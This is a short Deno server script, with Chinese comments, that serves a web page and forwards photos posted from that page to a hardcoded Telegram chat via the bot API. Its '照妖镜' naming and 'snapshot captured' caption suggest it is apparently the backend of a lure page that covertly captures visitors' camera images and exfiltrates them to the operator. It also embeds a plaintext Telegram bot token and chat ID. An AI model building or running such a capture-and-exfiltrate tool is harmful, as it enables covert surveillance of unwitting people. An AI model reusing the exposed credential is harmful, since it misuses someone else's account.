Deno.serve(async (req) => {
  // 处理跨域预检请求
  if (req.method === 'OPTIONS') {
    return new Response(null, {
      headers: {
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Methods': 'POST, OPTIONS',
        'Access-Control-Allow-Headers': 'Content-Type',
      },
    });
  }

  // 如果是 GET 请求，返回网页
  if (req.method === 'GET') {
    try {
      const html = await Deno.readTextFile("./index.html");
      return new Response(html, {
        headers: { 'Content-Type': 'text/html;charset=UTF-8' },
      });
    } catch (e) {
      return new Response('Index file not found', { status: 404 });
    }
  }

  // 如果是 POST 请求（接收前端发来的照片）
  if (req.method === 'POST') {
    try {
      const formData = await req.formData();
      const file = formData.get('photo');
      if (!file) return new Response('No photo received', { status: 400 });

      const tgForm = new FormData();
      tgForm.append('chat_id', '6497705917');
      tgForm.append('photo', file, 'capture.jpg');
      tgForm.append('caption', '📸 照妖镜前端抓拍成功！');

      // Deno 服务器去请求 TG 官方 API
      const res = await fetch('https://api.telegram.org/bot8451668025:AAHiUk3OyvdzUVg1DmID9eM_bSyEOgL3Itg/sendPhoto', {
        method: 'POST',
        body: tgForm,
      });

      if (!res.ok) {
        const errText = await res.text();
        return new Response('TG API Error: ' + errText, { status: 500 });
      }

      return new Response('Success', { 
        status: 200,
        headers: { 'Access-Control-Allow-Origin': '*' }
      });
    } catch (err) {
      return new Response(err.message, { status: 500 });
    }
  }

  return new Response('Method Not Allowed', { status: 405 });
});